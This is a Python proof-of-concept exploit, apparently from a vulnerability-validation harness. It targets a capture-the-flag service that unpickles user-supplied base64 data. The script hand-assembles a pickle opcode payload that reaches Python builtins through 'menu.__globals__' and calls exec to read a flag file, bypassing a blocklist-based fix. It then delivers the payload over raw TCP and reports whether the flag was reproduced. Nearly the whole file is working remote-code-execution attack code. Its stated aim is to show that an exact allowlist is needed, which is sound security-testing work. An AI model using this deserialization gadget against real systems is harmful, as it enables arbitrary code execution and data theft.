"""Variant (class: unsafe deserialization, CWE-502) - defeats a widened name blocklist.

Same sink and entry point as the PoC, but it reaches the builtins through a *different* app
attribute (``menu.__globals__`` instead of ``Phreaks.__init__.__globals__``) and uses ``exec`` with
a Python file read instead of ``eval``/``os``. This defeats the bad-fix control, which merely widens
the deny list (adding names such as ``Phreaks`` and ``view_members``): the dotted-prefix check still
leaves every other module attribute whose ``__globals__`` reaches ``__builtins__`` reachable, so
``menu.__globals__`` slips through and the flag is still read. It proves the fix must be an exact
``(module, name)`` allowlist, not an ever-growing blocklist.

Contract: as ``poc_target.py`` (argv[1] = edge URL -> raw TCP; ARES_RUN_FLAG = fresh flag; verdict
is the last stdout line + exit code; the flag is never printed).
"""
import base64
import os
import socket
import sys
import urllib.parse

flag = os.environ["ARES_RUN_FLAG"]
loc = urllib.parse.urlsplit(sys.argv[1])
HOST = loc.hostname or "127.0.0.1"
PORT = loc.port or 1337


def _g(module, name):
    return b"c" + module.encode() + b"\n" + name.encode() + b"\n"


def _u(s):
    b = s.encode("utf-8")
    return b"\x8c" + bytes([len(b)]) + b


def rce_payload(app_attr, builtin, cmd):
    return (b"\x80\x04"
            + _g("app", f"{app_attr}.__getitem__") + _u("__builtins__") + b"\x85" + b"R" + b"q\x00"
            + _g("app", "__setattr__") + _u("bdict") + b"h\x00" + b"\x86" + b"R" + b"0" + b"0"
            + _g("app", "bdict.__getitem__") + _u(builtin) + b"\x85" + b"R"
            + _u(cmd) + b"\x85" + b"R" + b".")


payload = rce_payload("menu.__globals__", "exec", 'print(open("flag.txt").read())')
b64 = base64.b64encode(payload)


def until(sock, needle, cap=1 << 17):
    buf = b""
    while needle not in buf and len(buf) < cap:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    return buf


try:
    sock = socket.create_connection((HOST, PORT), timeout=25)
    sock.settimeout(15)
    out = until(sock, b"> ")
    sock.sendall(b"2\n")
    out += until(sock, b": ")
    sock.sendall(b64 + b"\n")
    out += until(sock, b"> ")
    sock.sendall(b"1\n")
    out += until(sock, b"> ")
    sock.sendall(b"3\n")
    try:
        out += sock.recv(1 << 16)
    except OSError:
        pass
    sock.close()
    body = out.decode("utf-8", "replace")
except (OSError, socket.timeout):
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
